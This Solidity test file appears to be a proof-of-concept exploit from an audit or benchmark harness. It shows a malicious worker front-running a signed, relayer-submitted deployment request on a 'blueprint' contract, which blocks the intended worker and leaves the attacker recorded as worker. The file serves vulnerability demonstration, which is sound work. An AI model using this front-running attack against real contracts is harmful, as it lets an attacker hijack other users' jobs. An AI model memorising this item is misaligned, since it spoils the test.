// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_509_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address worker = address(0xB0B);
        address attacker = address(0xBAD);
        _attacker(attacker);

        // Setup NFT + whitelist for signed agent creation
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        nft.mint(signer, 1);
        blueprint.addWhitelistAddress(signer);

        // Request A: normal deployment request, intended worker picks up (probe before)
        bytes32 projA = keccak256("projA");
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(projA, "proposalA", "serverA");
        vm.prank(worker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projA, reqA)
        );
        assertTrue(okBefore, "legit pickup before attack failed");

        // Request B: whitelisted user signs, relayer submits
        bytes32 projB = keccak256("projB");
        string memory propB = "proposalB";
        string memory srvB = "serverB";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projB, propB, srvB);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        address relayer = address(0xCAFE);
        vm.prank(relayer);
        bytes32 reqB = blueprint.createAgentWithWhitelistUsersWithSig(projB, propB, address(0), srvB, 1, sig);

        // Malicious worker front-runs and picks up request B
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projB, reqB);

        // Intended worker can no longer pick up request B (probe after)
        vm.prank(worker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projB, reqB)
        );
        assertFalse(okAfter, "intended worker pickup should be blocked");

        // Confirm stuck state: attacker recorded as worker
        (, address dw) = blueprint.requestDeploymentStatus(reqB);
        assertEq(dw, attacker, "attacker not recorded as worker");
    }
}
